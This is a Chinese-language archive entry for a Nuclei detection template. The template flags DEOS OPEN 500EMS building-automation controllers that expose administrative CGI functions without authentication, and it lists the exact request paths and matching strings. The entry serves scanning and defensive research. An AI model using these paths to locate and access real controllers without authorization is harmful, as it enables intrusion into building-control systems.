---
title: 'deos-open500ems-panel: DEOS OPEN 500EMS Controller - Admin Exposure'
cve: ''
severity: 高危
type: ''
vendor: ''
product: deos-open500ems-panel
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/deos-open500-admin.yaml
biupoc_url: https://poc.biu.life/ti/54BB1vMZYdX0nL6p4Jbpacs_NNIRgvkMwg7VVkTQ7Vt77h0LZh_cvQS7eBA3XfM0EgrCGLhuFrbZVuMN5bmC6EzW3syCaclj-SXTsc2-RxwsWaamNKQ0xz-e
references:
- https://s4e.io/tools/deos-open-500ems-controller-admin-exposure-vulnerability-detection-scanner
- https://www.deos-ag.com/en/products/ddc-controller/open-600-ems-open-500-ems/
- https://www.deos-ag.com/wp-content/uploads/2020/06/deos-ag-en-BR_OPEN-EMS_EN_2021-05-03_web.pdf
- https://www.scribd.com/document/750003702/nykaa
- https://www.deos-ag.com/en/products/ddc-controller/openview/
---

# deos-open500ems-panel: DEOS OPEN 500EMS Controller - Admin Exposure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/54BB1vMZYdX0nL6p4Jbpacs_NNIRgvkMwg7VVkTQ7Vt77h0LZh_cvQS7eBA3XfM0EgrCGLhuFrbZVuMN5bmC6EzW3syCaclj-SXTsc2-RxwsWaamNKQ0xz-e) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：deos-open500ems-panel
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The DEOS OPEN 500EMS controller exposes administrative functions without authentication.

## PoC

```yaml
id: deos-open500ems-panel

info:
  name: DEOS OPEN 500EMS Controller - Admin Exposure
  author: sullo
  severity: high
  description: |
    The DEOS OPEN 500EMS controller exposes administrative functions without authentication.
  reference:
    - https://www.deos-ag.com/
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:N/A:N
    cvss-score: 8.6
    cwe-id: CWE-284
  metadata:
    max-request: 2
  tags: openv500,disclosure,panel,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/cgi-bin/cosmobdf.cgi?function=0"
      - "{{BaseURL}}/cgi-bin/cosmobdf.cgi?function=1"

    matchers-condition: and
    matchers:
      - type: status
        status:
          - 200

      - type: word
        part: body
        words:
          - '<b>OPENview</b>'
          - '/cgi-bin/cosmobdf.cgi?function=12'
          - '/cgi-bin/cosmobdf.cgi?function=2'
        condition: or
# digest: 490a004630440220590a85a137bd5910ff072099eebafdf6a5741496d7a8478a37ecec49579f0537022060af5900f28b79a9b13797b619b2723cb3d12b566aae4a1e3475934d9f1c663c:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_deos-open500ems-panel-deos-open-500ems-controller-admin-exposure.yaml`](../../pocs/2025/2025_deos-open500ems-panel-deos-open-500ems-controller-admin-exposure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/deos-open500-admin.yaml
- https://s4e.io/tools/deos-open-500ems-controller-admin-exposure-vulnerability-detection-scanner
- https://www.deos-ag.com/en/products/ddc-controller/open-600-ems-open-500-ems/
- https://www.deos-ag.com/wp-content/uploads/2020/06/deos-ag-en-BR_OPEN-EMS_EN_2021-05-03_web.pdf
- https://www.scribd.com/document/750003702/nykaa
- https://www.deos-ag.com/en/products/ddc-controller/openview/
